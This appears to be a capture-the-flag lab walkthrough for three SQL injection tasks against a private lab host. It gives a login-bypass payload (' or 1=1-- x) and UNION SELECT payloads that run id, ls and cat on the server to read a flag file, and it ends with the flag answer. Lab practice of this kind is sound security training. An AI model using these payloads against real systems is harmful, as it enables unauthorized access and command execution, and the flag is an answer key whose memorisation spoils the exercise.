## 10.1 p
```bash
#Open http://192.168.100.60/ in the browser
#In the login panel, enter the following SQL Injection payload:
# ' or 1=1-- x
#Submit the form to bypass login (task completes automatically)
```

## 10.2 p
```bash
#Open http://192.168.100.60/ in the browser
#Append the following SQL Injection payload to the URL:
# ?id=123 union select 'id','id','id'-- x
#The page displays the result of the id command (www-data)
#Submit/verify the task on the platform
```

## 10.3 p
```bash
#Open http://192.168.100.60/ in the browser
#First, list files in the current directory using the URL parameter:
# ?id=123 union select 'ls','ls','ls'-- x
#Find flag3_1gaf.txt in the displayed list
#Then read the flag using:
# ?id=123 union select 'id','id','cat flag3_1gaf.txt'-- x
#Copy the displayed flag and submit it on the platform
```

> **Answer:** `PJATK{CommandDB_848338d}`
